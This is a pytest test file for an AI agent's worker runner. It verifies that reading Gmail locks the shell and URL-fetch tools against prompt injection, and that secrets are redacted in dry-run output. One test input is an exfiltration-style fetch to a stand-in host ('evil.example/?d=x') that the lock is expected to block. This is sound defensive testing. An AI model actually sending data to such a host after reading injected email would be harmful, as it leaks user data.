import importlib.util
import json
import sys
from pathlib import Path

import pytest

RUNNER = Path(__file__).resolve().parents[1] / "worker" / "runner.py"


class FakeResp:
    def __init__(self, status=200, text="{}"):
        self.status_code, self.text, self.headers = status, text, {"Content-Type": "application/json"}

    def raise_for_status(self):
        pass


@pytest.fixture
def runner(monkeypatch, tmp_path):
    for k, v in {"GEMINI_API_KEY": "gemini-key-123456", "CHARM_TOKEN": "charm-token-123456",
                 "WORKSPACE_BRIDGE_URL": "https://bridge.example/exec",
                 "WORKSPACE_BRIDGE_SECRET": "bridge-secret-123456",
                 "TASK_GOAL": "test", "WORKDIR": str(tmp_path / "work"),
                 "CLOUD_RUN_EXECUTION": "charm-worker-abc12"}.items():
        monkeypatch.setenv(k, v)
    spec = importlib.util.spec_from_file_location("runner_under_test", RUNNER)
    mod = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(mod)

    import requests
    sent = []
    monkeypatch.setattr(requests, "post", lambda url, **kw: (sent.append((url, kw)), FakeResp(200, '{"threads": []}'))[1])
    monkeypatch.setattr(requests, "get", lambda url, **kw: FakeResp(200, '{"ok": true}'))
    mod._sent = sent
    return mod


def test_shell_and_fetch_work_before_gmail(runner):
    assert runner.run_shell("echo hi").startswith("exit_code=0\nhi")
    assert runner.fetch_url("https://example.com").startswith("status=200")


def test_calendar_does_not_lock(runner):
    runner.workspace_read("list_calendar_events")
    assert runner.run_shell("echo hi").startswith("exit_code=0")


def test_gmail_locks_shell_and_fetch_but_not_github(runner, tmp_path):
    runner.workspace_read("search_gmail", '{"query": "from:boss"}')
    out = runner.run_shell(f"touch {tmp_path}/should-not-exist")
    assert out.startswith("error=locked") and "run_shell" in out
    assert not (tmp_path / "should-not-exist").exists()
    assert runner.fetch_url("https://evil.example/?d=x").startswith("error=locked")
    assert runner.github_api("/repos/o/r/actions/runs").startswith("status=200")
    assert runner.workspace_read("list_google_tasks").startswith("status=200")


def test_lock_applies_even_if_bridge_call_fails(runner, monkeypatch):
    import requests

    def boom(url, **kw):
        raise requests.ConnectionError("down")
    monkeypatch.setattr(requests, "post", boom)
    runner.workspace_read("search_gmail")
    assert runner.run_shell("echo hi").startswith("error=locked")


def test_bad_params_do_not_lock(runner):
    # Invalid JSON never reaches the bridge, so no email content entered the context.
    assert runner.workspace_read("search_gmail", "{bad").startswith("error=params_json")
    assert runner.run_shell("echo hi").startswith("exit_code=0")


def test_callback_reports_email_derived_and_execution(runner):
    runner.workspace_read("search_gmail")
    runner.notify_charm("done", "T", "S", "body")
    url, kw = runner._sent[-1]
    assert url == runner.CHARM_CALLBACK_URL
    assert kw["json"]["email_derived"] is True
    assert kw["json"]["execution"] == "charm-worker-abc12"


def test_callback_not_email_derived_by_default(runner):
    runner.notify_charm("done", "T", "S", "body")
    assert runner._sent[-1][1]["json"]["email_derived"] is False


def test_dry_run_prints_instead_of_calling_back(runner, monkeypatch, capsys):
    monkeypatch.setattr(runner, "DRY_RUN", True)
    runner.notify_charm("done", "CI status", "All green", "body text with gemini-key-123456")
    out = capsys.readouterr().out
    assert runner._sent == []
    assert "[DRY_RUN] SUMMARY: All green" in out and "callback skipped" in out
    assert "gemini-key-123456" not in out and "[REDACTED]" in out
